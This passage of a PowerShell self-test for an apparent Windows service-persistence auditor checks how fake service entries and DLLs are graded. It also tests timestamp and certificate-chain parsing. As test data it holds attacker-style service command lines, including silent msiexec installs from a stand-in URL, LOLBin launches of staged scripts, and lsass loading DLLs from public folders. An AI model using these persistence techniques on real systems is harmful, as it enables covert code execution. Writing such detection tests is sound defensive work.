        T 'Service: a Windows-signed DLL in System32 not on record is listed, not cleared' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch '^\[INFO\] .*not a service DLL this check has on record') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzgone' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 '%SystemRoot%\System32\dzgone.dll'))
        T 'Service: a ServiceDll that is not on disk, in System32, is a stale entry: listed, nothing runs' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch 'not on disk -- a stale entry') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dznodll' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 ''))
        T 'Service: a shared-host service that names no ServiceDll is a WARNING' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'names no ServiceDll') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzgrp' '%SystemRoot%\system32\svchost.exe -k dzNoSuchGroup -p' 32 2 '%SystemRoot%\System32\appinfo.dll'))
        T 'Service: a svchost group Windows does not define is a WARNING, whatever DLL it names' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'a group Windows does not define') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzlate' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 '%SystemRoot%\System32\appinfo.dll'))
        T 'Service: a service its svchost group does not list is a WARNING, even with Windows'' own DLL' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'does not include it') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzlate' '%SystemRoot%\system32\svchost.exe -k netsvcs -p -s Other' 32 2 '%SystemRoot%\System32\appinfo.dll'))
        T 'Service: svchost told to run another service''s name (-s) is graded as itself, and raised' ($svr.Sev -ne 'OK') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 3 '%SystemRoot%\System32\appinfo.dll')) $true $false
        T 'Service: when the svchost group list cannot be read, that is a raised gap, and no all-clear is said' ($svr.Gap -eq 'WARNING' -and @($svr.Lines | Where-Object { $_ -cmatch '^\[OK\] Services' }).Count -eq 0) (@($svr.Lines) -join ' | ')

        # The retrospective's census, as service ImagePaths: every line raised,
        # whatever the program's signature (the old check cleared each
        # Microsoft-signed host, whatever it was handed).
        Add-File 'C:\Windows\System32\wscript.exe' 'ms'
        Add-File 'C:\Windows\System32\msiexec.exe' 'ms'
        foreach ($c in @('"C:\Windows\System32\wscript.exe" C:\ProgramData\dz\x.vbs', '"C:\Windows\System32\rundll32.exe" C:\ProgramData\dz\x.dll,Start',
                         '"C:\Windows\System32\msiexec.exe" /i C:\ProgramData\dz\x.msi /qn', '"C:\ProgramData\dz\agent.exe"', '"C:\ProgramData\dz\agent.exe" --silent',
                         'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -File C:\ProgramData\dz\x.ps1', '"C:\Windows\System32\cmd.exe" /c C:\ProgramData\dz\x.bat',
                         '"C:\Windows\System32\regsvr32.exe" /s C:\ProgramData\dz\x.dll', '"C:\Windows\System32\msiexec.exe" /i https://example.invalid/x.msi /qn', 'C:\Users\Public\x.exe')) {
            $svr = SvcOne 'dzcensus' $c
            T "Service census: '$c' is raised" (($svr.Sev -eq 'WARNING' -or $svr.Sev -eq 'CRITICAL') -and [string]$svr.Lines[0] -cmatch "^\[(WARNING|CRITICAL)\] Service 'dzcensus'") ([string]$svr.Lines[0])
        }

        # Every rule of the DLL a host loads.
        Add-File 'C:\Windows\System32\dzuns.dll' 'unsigned'
        Add-File 'C:\ProgramData\dz\ms.dll' 'ms'
        Add-File 'C:\Program Files\dz\ms.dll' 'ms'
        function SvcDll { param([string]$Name, [string]$Dll, [string]$DllKind = 'ExpandString')
            return (SvcRep @((Svc $Name '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 $Dll 'ExpandString' $DllKind)))
        }
        $svcGroups['netsvcs'] = @($svcGroups['netsvcs']) + @('dzd1', 'dzd2', 'dzd3', 'dzd4', 'dzd5', 'dzd6', 'dzd7')
        $svr = SvcDll 'dzd1' '%SystemRoot%\System32\dzuns.dll'
        T 'Service DLL: an unsigned DLL svchost loads, even from System32, is a WARNING naming why' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'which is not validly signed \(NotSigned\)') ([string]$svr.Lines[0])
        $svr = SvcDll 'dzd2' 'C:\ProgramData\dz\gone.dll'
        T 'Service DLL: a DLL that is not there, in a folder a standard user may write to, is a WARNING (one placed there later is loaded)' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'a file that is not there, in a folder a standard user may be able to write to') ([string]$svr.Lines[0])
        $svr = SvcDll 'dzd3' '%SystemRoot%\System32\appinfo.dll' 'Binary'
        T 'Service DLL: a ServiceDll that is not text is a WARNING' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'stored as Binary, not as text') ([string]$svr.Lines[0])
        $svr = SvcDll 'dzd4' '%ProgramData%\dz\ms.dll' 'String'
        T 'Service DLL: a plain-text ServiceDll (REG_SZ) holding a %variable% is a WARNING' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'plain text \(REG_SZ\) holding a %variable%') ([string]$svr.Lines[0])
        $o0 = $script:opened.Count
        $svr = SvcDll 'dzd5' '\\192.0.2.9\share\x.dll'
        $oNew = @($script:opened | Select-Object -Skip $o0)
        T 'Service DLL: a DLL on a share is named and never opened' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'not a plain file on a local fixed drive' -and @($oNew | Where-Object { (Get-AsciiFold ([string]$_)) -cmatch '192\.0\.2\.9' }).Count -eq 0) ([string]$svr.Lines[0])
        $svr = SvcDll 'dzd6' 'C:\ProgramData\dz\ms.dll'
        T 'Service DLL: a Windows-signed DLL in a folder a standard user may write to is a WARNING that says so (anyone who can write there can replace it)' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'from a folder a standard user may be able to write to') ([string]$svr.Lines[0])
        $svr = SvcDll 'dzd7' 'C:\Program Files\dz\ms.dll'
        T 'Service DLL: a Windows-signed DLL outside System32, even in an administrator''s folder, is a WARNING: a Windows file moved' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'a Windows file moved') ([string]$svr.Lines[0])
        # A Windows DLL row needs the name the file was built under, not only
        # its place.
        Add-File 'C:\Windows\System32\qmgr.dll' 'ms' '' 'other.dll'
        $svcGroups['netsvcs'] = @($svcGroups['netsvcs']) + @('dzd8')
        $svr = SvcDll 'dzd8' '%SystemRoot%\System32\qmgr.dll'
        T 'Service DLL: a file at a measured DLL''s place but built under another name is listed, never [OK]' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch '^\[INFO\] .*not a service DLL this check has on record') ([string]$svr.Lines[0])
        # A service its group lists, told -s another name or handed more:
        # not Windows' form, so graded as svchost itself.
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p -s Other' 32 3 '%SystemRoot%\System32\appinfo.dll'))
        T 'Service: svchost told -s another service''s name is not the shared host''s form, even for a service its group lists' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'svchost\.exe, a Microsoft program this check knows no service use for') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p -x' 32 3 '%SystemRoot%\System32\appinfo.dll'))
        T 'Service: svchost handed anything after its group and switches is not the shared host''s form, even for a service its group lists' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'svchost\.exe, a Microsoft program this check knows no service use for') ([string]$svr.Lines[0])

        # lsass itself not what it should be AND told to load a DLL from a
        # staging folder: the worse verdict wins, and both are said.
        Add-File 'C:\Windows\System32\lsass.exe' 'unsigned'
        $svr = SvcRep @((Svc 'dzlsa2' '%SystemRoot%\system32\lsass.exe' 32 3 'C:\Users\Public\v.dll'))
        Add-File 'C:\Windows\System32\lsass.exe' 'ms'
        T 'Service: when lsass''s own line is raised and its DLL is worse, the DLL''s severity wins' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch '^\[CRITICAL\] .*staging path') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzlsa2' ('%SystemRoot%\system32\lsass.exe' + [string][char]0 + 'x') 32 3 'C:\Users\Public\v.dll'))
        T 'Service: a NUL right after lsass.exe cannot keep the DLL lsass loads from being graded -- a staging DLL is CRITICAL' ($svr.Sev -eq 'CRITICAL' -and (@($svr.Lines) -join ' ') -cmatch 'Public\\v\.dll') (@($svr.Lines) -join ' | ')
        Add-File 'C:\Windows\System32\lsass.exe' 'unsigned'
        $svr = SvcRep @((Svc 'dzlsa3' '%SystemRoot%\system32\lsass.exe' 32 3 '%SystemRoot%\System32\vendor.dll'))
        Add-File 'C:\Windows\System32\lsass.exe' 'ms'
        T 'Service: when lsass''s own line and its DLL are both raised, both are said on the service''s line' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'not validly signed.* \[WARNING\] .*lsass\.exe') ([string]$svr.Lines[0])

        # lsass.exe hosts services by ServiceDll too (measured: EFS, KeyIso,
        # LocalKdc, Netlogon, VaultSvc); SamSs runs in it with none.
        Add-File 'C:\Windows\System32\lsass.exe' 'ms'
        Add-File 'C:\Windows\System32\vaultsvc.dll' 'ms'
        $svr = SvcRep @((Svc 'VaultSvc' '%SystemRoot%\system32\lsass.exe' 32 3 'C:\Windows\System32\vaultsvc.dll' 'ExpandString' 'String'))
        T 'Service: a service lsass.exe hosts is graded by its DLL too -- Windows'' own measured DLL is [OK], naming lsass' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch "^\[OK\] Service 'VaultSvc': C:\\Windows\\System32\\vaultsvc\.dll \(signed by Microsoft Windows\), loaded by lsass\.exe") ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'SamSs' '%SystemRoot%\system32\lsass.exe' 32 2 '' 'ExpandString' ''))
        T 'Service: lsass.exe with no ServiceDll value is lsass''s own service, [OK] by its line' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch "^\[OK\] Service 'SamSs'") ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'VaultSvc' '%SystemRoot%\system32\lsass.exe' 32 3 'C:\Users\Public\v.dll'))
        T 'Service: lsass.exe told to load a DLL from a staging path is CRITICAL, though its own line is Windows''' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch 'service host \(lsass\.exe\) load a DLL from a staging path') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'VaultSvc' '%SystemRoot%\system32\lsass.exe' 32 3 '%SystemRoot%\System32\vendor.dll'))
        T 'Service: lsass.exe told to load another vendor''s DLL is a WARNING' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzlsa' 'C:\ProgramData\dz\agent.exe' 32 3 'C:\Users\Public\v.dll'))
        T 'Service: a ServiceDll beside a program that is not a Windows service host is not what runs: the program is graded' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'agent\.exe') ([string]$svr.Lines[0])

        # MSIX: a package Windows lists as Store- or System-signed (the live
        # reader hands the judgement that signer) is another vendor's program.
        Add-File 'C:\Program Files\WindowsApps\Intel.Gfx_1.0_x64__8j3e\svc.exe' 'vendor'
        $script:disk[(Get-AsciiFold 'C:\Program Files\WindowsApps\Intel.Gfx_1.0_x64__8j3e\svc.exe')].CN = 'MSIX package Intel.Gfx_1.0_x64__8j3e, signed (Store)'
        $svr = SvcRep @((Svc 'dzstore' '"C:\Program Files\WindowsApps\Intel.Gfx_1.0_x64__8j3e\svc.exe"'))
        T 'Service: a program in a Store-signed MSIX package, handed nothing, is listed as another vendor''s (the benign corpus'' [svc-msix-catalog-signed])' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch "^\[INFO\] Service 'dzstore' runs .*MSIX package \S+, signed \(Store\)\), another vendor's program handed nothing but plain switches") ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzstore' '"C:\Program Files\WindowsApps\Intel.Gfx_1.0_x64__8j3e\svc.exe" --config C:\ProgramData\dz\x.cfg'))
        T 'Service: the same program handed a path is a WARNING' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'something this check cannot account for') ([string]$svr.Lines[0])

        # MSIX: a package only an administrator can look up.
        Add-File 'C:\Program Files\WindowsApps\Pkg_1.0_x64__abc\svc.exe' 'msixdefer'
        $svr = SvcRep @((Svc 'dzmsix' '"C:\Program Files\WindowsApps\Pkg_1.0_x64__abc\svc.exe"')) $false
        T 'Service: on a standard-user token, a program in an MSIX package the token cannot look up is a counted deferral, never a row' ($svr.Sev -eq 'OK' -and $svr.Deferred -eq 1 -and @($svr.Lines | Where-Object { $_ -cmatch '^\[DEFERRED - ADMIN REQUIRED\] Services: 1 service\(s\) run a program inside an MSIX package .*dzmsix' }).Count -eq 1 -and @($svr.Lines | Where-Object { $_ -cmatch "Service 'dzmsix'" }).Count -eq 0) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'dzmsix' '"C:\Program Files\WindowsApps\Pkg_1.0_x64__abc\svc.exe"')) $true
        T 'Service: the same unresolved package on an administrator''s token is raised' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzmsix' '"C:\Program Files\WindowsApps\Pkg_1.0_x64__abc\svc.exe" /c whoami')) $false
        T 'Service: an MSIX program handed a non-switch argument is not deferred, even on a standard-user token' ($svr.Sev -eq 'WARNING' -and $svr.Deferred -eq 0 -and @($svr.Lines | Where-Object { $_ -cmatch "^\[WARNING\] Service 'dzmsix'" }).Count -eq 1) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'dzmsix' ('"C:\Program Files\WindowsApps\Pkg_1.0_x64__abc\svc.exe"' + [string][char]0 + 'C:\Users\Public\x.exe'))) $false
        T 'Service: an MSIX program with text hidden after a NUL is never deferred, even on a standard-user token' ($svr.Sev -eq 'WARNING' -and $svr.Deferred -eq 0 -and [string]$svr.Lines[0] -cmatch 'holds a NUL character') ([string]$svr.Lines[0])

        # Variables are the machine's, never this account's. A user's own
        # variable can point a name anywhere, %SystemRoot% included.
        $savedFoo = $env:DZMACHINE; $savedBar = $env:DZUSERONLY
        $env:DZMACHINE = 'C:\Windows\System32'; $env:DZUSERONLY = 'C:\Windows\System32'
        $svcGroups['netsvcs'] = @($svcGroups['netsvcs']) + @('dzenv3')
        $svr = SvcOne 'dzenv1' '%DZMACHINE%\spoolsv.exe'
        T 'Service: a %variable% is filled in from the machine''s environment, not the auditing user''s (the user''s points at System32, the machine''s at ProgramData)' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'C:\\ProgramData\\dz\\spoolsv\.exe') ([string]$svr.Lines[0])
        $svr = SvcOne 'dzenv2' '%DZUSERONLY%\spoolsv.exe'
        T 'Service: a %variable% only this account defines is a WARNING -- what Windows starts is not something this check can tell' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch "variable the machine's environment does not define \(or defines twice\): %DZUSERONLY% --") ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzenv3' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 '%DZUSERONLY%\appinfo.dll'))
        T 'Service DLL: a ServiceDll holding a variable only this account defines is a WARNING' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch "variable the machine's environment does not define") ([string]$svr.Lines[0])
        $env:DZMACHINE = $savedFoo; $env:DZUSERONLY = $savedBar
        # What the door refused is never opened afterwards (the when-line).
        $svcGroups['netsvcs'] = @($svcGroups['netsvcs']) + @('dzd9')
        $svr = SvcDll 'dzd9' '\\192.0.2.9\share\x.dll'
        T 'Service DLL: a DLL on a share is handed to nothing that opens files (the row carries no file for the when-line)' (@($svr.Hits).Count -eq 1 -and ([string]@($svr.Hits)[0].File).Length -eq 0) (@($svr.Hits | ForEach-Object { [string]$_.File }) -join ', ')
        # A per-user instance that carries its own DLL is graded.
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 96 3 '%SystemRoot%\System32\appinfo.dll'), (Svc 'Appinfo_dz1' 'C:\Windows\system32\svchost.exe -k netsvcs -p' 224 3 'C:\Users\Public\x.dll'))
        T 'Service: a per-user instance carrying a ServiceDll of its own is graded, never counted under its template' ($svr.Sev -eq 'CRITICAL' -and @($svr.Lines | Where-Object { $_ -cmatch "^\[CRITICAL\] Service 'Appinfo_dz1'" }).Count -eq 1) (@($svr.Lines) -join ' | ')
        # A Windows program the table does not hold (the owner's rule).
        Add-File 'C:\Windows\System32\wbengine.exe' 'ms'
        Add-File 'C:\Windows\System32\dzcopy.exe' 'ms' '' 'cmd.exe'
        $svr = SvcOne 'wbengine' '"%SystemRoot%\system32\wbengine.exe"'
        T 'Service: a Windows program not on the table, built under its own name, handed nothing, is listed, not cleared' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch "^\[INFO\] Service 'wbengine' runs .*a Windows program built under its own name, in System32, that this check has no record of as a service on a clean Windows, handed nothing:") ([string]$svr.Lines[0])
        $svr = SvcOne 'wbengine' '"%SystemRoot%\system32\wbengine.exe" -k C:\ProgramData\dz\x'
        T 'Service: the same program handed anything but plain switches is named' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        $svr = SvcOne 'dzcopy' '%SystemRoot%\system32\dzcopy.exe'
        T 'Service: a Windows program built under another name than it carries is named, never listed' ($svr.Sev -ne 'OK') ([string]$svr.Lines[0])
        Add-File 'C:\Program Files\dz\winsvc.exe' 'ms'
        $svr = SvcOne 'dzmsout' '"C:\Program Files\dz\winsvc.exe"'
        T 'Service: a Windows-signed program outside the Windows folder is named, never listed as Windows'' own' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        Add-File 'C:\Windows\System32\dzcopy2.exe' 'ms' '' 'wbengine.exe'
        $svr = SvcOne 'dzcopy2' '%SystemRoot%\system32\dzcopy2.exe'
        T 'Service: a copy of an ordinary Windows program under another name (not a host) is named, never listed' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        # svchost.exe itself must be Windows' own.
        Add-File 'C:\Windows\System32\svchost.exe' 'unsigned'
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 3 '%SystemRoot%\System32\appinfo.dll'))
        Add-File 'C:\Windows\System32\svchost.exe' 'ms'
        T 'Service: when svchost.exe is not Windows'' own, a shared-host service is not graded by its DLL: the host is named' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'svchost\.exe .*not validly signed') ([string]$svr.Lines[0])
        # lsass, spelled another way.
        $svr = SvcRep @((Svc 'dzlsa4' 'C:\Windows\System32\.\lsass.exe' 32 3 'C:\Users\Public\v.dll'))
        T 'Service: lsass spelled with .\ still has the DLL it loads graded' ($svr.Sev -eq 'CRITICAL') ([string]$svr.Lines[0])
        # A deferral only for the rule it was written for.
        Add-File 'C:\Program Files\WindowsApps\Pkg_1.0_x64__abc\run.ps1' 'msixdefer'
        $svr = SvcRep @((Svc 'dzmsix2' '"C:\Program Files\WindowsApps\Pkg_1.0_x64__abc\run.ps1"')) $false
        T 'Service: a line raised by another rule is never deferred, though the file it names could not be looked up' ($svr.Sev -ne 'OK' -and $svr.Deferred -eq 0) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @(@{ Name = 'dzmsix3'; State = 'ok'; Error = ''; Type = 16; TypeKind = 'DWord'; Start = 2; Image = '"C:\Program Files\WindowsApps\Pkg_1.0_x64__abc\svc.exe"'; ImageKind = 'ExpandString'; Dll = '%SystemRoot%\System32\appinfo.dll'; DllKind = 'ExpandString'; DllKey = 'C:\ProgramData\dz\gone.dll'; DllKeyKind = 'String' }) $false
        T 'Service: a line that also names two different ServiceDlls is never deferred, though its program''s package could not be looked up' ($svr.Sev -eq 'WARNING' -and $svr.Deferred -eq 0 -and [string]$svr.Lines[0] -cmatch 'names two different ServiceDlls') (@($svr.Lines) -join ' | ')
        $svr = SvcOne 'dzdw' '' 2 '' 16 'DWord'
        T 'Service: an ImagePath stored as a number (no text at all) is named as not text, never as "no program"' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'stores what it runs as DWord, not as text') ([string]$svr.Lines[0])
        # The DER readers the timestamp check leans on (compiled here too; the
        # P/Invoke parts are never called by the self-test).
        if (-not ('DzChain' -as [type])) { Add-Type -TypeDefinition $script:DzChainSource -ErrorAction Stop }
        function DerBytes { param([int]$Tag, [byte[]]$Body)
            $len = $Body.Length; $hdr = New-Object System.Collections.Generic.List[byte]; $hdr.Add([byte]$Tag)
            if ($len -lt 0x80) { $hdr.Add([byte]$len) } elseif ($len -lt 0x100) { $hdr.Add(0x81); $hdr.Add([byte]$len) } else { $hdr.Add(0x82); $hdr.Add([byte]($len -shr 8)); $hdr.Add([byte]($len -band 0xFF)) }
            return [byte[]]($hdr.ToArray() + $Body)
        }
        $imp = [byte[]](1..32)
        $sha256Oid = [byte[]](0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01)
        $tst = DerBytes 0x30 ([byte[]]((DerBytes 0x02 ([byte[]]@(1))) + (DerBytes 0x06 ([byte[]](0x2A, 0x03))) + (DerBytes 0x30 ([byte[]]((DerBytes 0x30 ([byte[]]((DerBytes 0x06 $sha256Oid) + (DerBytes 0x05 ([byte[]]@()))))) + (DerBytes 0x04 $imp)))) + (DerBytes 0x02 ([byte[]]@(5))) + (DerBytes 0x18 ([Text.Encoding]::ASCII.GetBytes('20261221123045Z')))))
        $ho = ''; $hv = $null; $gt = [long]0
        $okTst = [DzChain]::TstInfo($tst, [ref]$ho, [ref]$hv, [ref]$gt)
        T 'MSIX timestamp: a TSTInfo is read -- its imprint''s hash (SHA-256), its value, and its time in UTC' ($okTst -and $ho -ceq '2.16.840.1.101.3.4.2.1' -and [Convert]::ToBase64String($hv) -ceq [Convert]::ToBase64String($imp) -and [DateTime]::FromFileTimeUtc($gt).ToString('yyyy-MM-dd HH:mm:ss') -ceq '2026-12-21 12:30:45') ("$okTst $ho $gt")
        $bad = [byte[]]($tst[0..($tst.Length - 3)])
        T 'MSIX timestamp: a TSTInfo cut short, or not a TSTInfo at all, is not read' (-not [DzChain]::TstInfo($bad, [ref]$ho, [ref]$hv, [ref]$gt) -and -not [DzChain]::TstInfo([byte[]](0x04, 0x01, 0x00), [ref]$ho, [ref]$hv, [ref]$gt) -and $null -eq [DzChain]::SignerSignature([byte[]](0x30, 0x00))) ''
        # The signature value, against .NET's own reading where it has one
        # (SignerInfo.GetSignature: .NET 5 and later; Windows PowerShell
        # 5.1's .NET Framework has none, so there it is said, not skipped
        # silently). Windows PowerShell 5.1 does not load the CMS classes
        # until asked (measured: the first CI run of this case could not
        # find ContentInfo).
        Add-Type -AssemblyName System.Security -ErrorAction SilentlyContinue
        try {
            $rsaT = [System.Security.Cryptography.RSA]::Create(2048)
            $reqT = New-Object System.Security.Cryptography.X509Certificates.CertificateRequest('CN=dz self-test', $rsaT, [System.Security.Cryptography.HashAlgorithmName]::SHA256, [System.Security.Cryptography.RSASignaturePadding]::Pkcs1)
            # A PFX round trip: .NET Framework's CMS signer cannot reach the
            # key of a certificate made in memory. Not persisted.
            $certT = $reqT.CreateSelfSigned((Get-Date).AddDays(-1), (Get-Date).AddDays(1))
            $certT = [System.Security.Cryptography.X509Certificates.X509Certificate2]::new($certT.Export([System.Security.Cryptography.X509Certificates.X509ContentType]::Pfx, 'dz'), 'dz', [System.Security.Cryptography.X509Certificates.X509KeyStorageFlags]::Exportable)
            $cmsT = New-Object System.Security.Cryptography.Pkcs.SignedCms((New-Object System.Security.Cryptography.Pkcs.ContentInfo(, [byte[]](1, 2, 3))))
            $signerT = New-Object System.Security.Cryptography.Pkcs.CmsSigner($certT)
            $signerT.IncludeOption = [System.Security.Cryptography.X509Certificates.X509IncludeOption]::EndCertOnly
            $cmsT.ComputeSignature($signerT)
            $mine = [DzChain]::SignerSignature($cmsT.Encode())
            if ($cmsT.SignerInfos[0].PSObject.Methods['GetSignature']) {
                T 'MSIX timestamp: the signature value read from the DER is .NET''s own' ($null -ne $mine -and [Convert]::ToBase64String($mine) -ceq [Convert]::ToBase64String($cmsT.SignerInfos[0].GetSignature())) ''
            } else {
                T 'MSIX timestamp: the signature value read from the DER is the length an RSA-2048 signature has (this .NET has no reading of its own to compare)' ($null -ne $mine -and $mine.Length -eq 256) ''
            }
        } catch { T 'MSIX timestamp: a signature could be made to read back' $false (Get-OneLine $_.Exception.Message) }
        T 'MSIX chain: the chain must END at a pinned Microsoft root, by thumbprint (either case), and never by peer trust' ((Test-PinnedEnd '3B1EFD3A66EA28B16697394703A72CA340A05BD5' 0) -and (Test-PinnedEnd '8f43288ad272f3103b6fb1428485ea3014c0bcfe' 0) -and -not (Test-PinnedEnd '3B1EFD3A66EA28B16697394703A72CA340A05BD5' (0x800)) -and -not (Test-PinnedEnd 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA' 0) -and -not (Test-PinnedEnd '' 0) -and -not (Test-PinnedEnd '3B1EFD3A66EA28B16697394703A72CA340A05BD5' $null)) ''
        T 'MSIX chain: a status reads as eight hex digits, and a failed build as no chain' ((Get-StatusText 0) -ceq '0x00000000' -and (Get-StatusText (0x10020)) -ceq '0x00010020' -and (Get-StatusText (-1)) -ceq 'no chain' -and (Get-StatusText $null) -ceq 'no chain') ''
        T 'MSIX chain: only a chain with no fault is accepted -- an expired signer is never accepted as such (a verified timestamp builds the chain as at its time instead), nor a wrong usage, an untrusted root, a partial chain or no chain at all' ((Test-ChainStatusOk 0) -and -not (Test-ChainStatusOk 1) -and -not (Test-ChainStatusOk (0x10)) -and -not (Test-ChainStatusOk (0x20)) -and -not (Test-ChainStatusOk (0x21)) -and -not (Test-ChainStatusOk (0x10000)) -and -not (Test-ChainStatusOk (0x8)) -and -not (Test-ChainStatusOk (0x4000000)) -and -not (Test-ChainStatusOk (-1)) -and -not (Test-ChainStatusOk $null)) ''
        # The Type is a number, or the key is named.
        $svr = SvcRep @((Svc 'dztype' '%SystemRoot%\System32\spoolsv.exe' 16 2 '' 'ExpandString' 'ExpandString' 'ok' 'Binary'))
        T 'Service: a Type stored as anything but a number is named, never counted away' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'stores its Type as Binary') ([string]$svr.Lines[0])
        # The NT form, stored as plain text.
        $svr = SvcOne 'Spooler' '\SystemRoot\System32\spoolsv.exe' 2 '' 16 'String'
        T 'Service: \SystemRoot\ in a plain-text value is named as the NT form, not as a %variable%' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'in the form Windows uses for drivers') ([string]$svr.Lines[0])
        # Leftover % after the machine's variables, and too many variables.
        $svcEnv['dzpct'] = 'C:\ProgramData\%DZUSERONLY%'
        $svr = SvcOne 'dzpct' '%DZPCT%\x.exe'
        T 'Service: a machine variable whose value holds another % is named, never filled in from this account' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch "still holds a % once the machine's variables are filled in") ([string]$svr.Lines[0])
        $svr = SvcOne 'dzpad' (('%dzmachine%' * 65) + '\x.exe')
        T 'Service: more variables than any real line holds is named, and the rest is not filled in' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch "more than 64 variables") ([string]$svr.Lines[0])
        [void]$svcEnv.Remove('dzpct')
        # A moved Windows program, a launcher, a Windows DLL outside System32.
        Add-File 'C:\Windows\Help\dz\winsvc2.exe' 'ms'
        $svr = SvcOne 'dzmoved' '"C:\Windows\Help\dz\winsvc2.exe"'
        T 'Service: a Windows program in another folder under Windows (a moved copy beside what it loads) is named, never listed' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        Add-File 'C:\Windows\System32\conhost.exe' 'ms'
        $svr = SvcOne 'dzconhost' '%SystemRoot%\System32\conhost.exe'
        T 'Service: a console host with no arguments (it starts cmd, which runs its AutoRun) is named, never listed' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        Add-File 'C:\Windows\Help\dz\ms.dll' 'ms'
        $svcGroups['netsvcs'] = @($svcGroups['netsvcs']) + @('dzd10')
        $svr = SvcDll 'dzd10' 'C:\Windows\Help\dz\ms.dll'
        T 'Service DLL: a Windows DLL under the Windows folder but outside System32 is a Windows file moved' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'outside System32, a Windows file moved') ([string]$svr.Lines[0])
        # Instances: only under a real per-user template, with Windows' suffix.
        $svr = SvcRep @((Svc 'dzdrvt' 'C:\ProgramData\dz\agent.exe' 1 3), (Svc 'dzdrvt_bb7bf' 'C:\ProgramData\dz\agent.exe' 224 3))
        T 'Service: an instance whose "template" is a driver is graded, never counted away' ($svr.Sev -ne 'OK' -and @($svr.Lines | Where-Object { $_ -cmatch "Service 'dzdrvt_bb7bf'" }).Count -eq 1) (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'dznot' 'C:\ProgramData\dz\agent.exe' 0 3 '' 'ExpandString' 'ExpandString' 'ok' ''), (Svc 'dznot_bb7bf' 'C:\ProgramData\dz\agent.exe' 224 3))
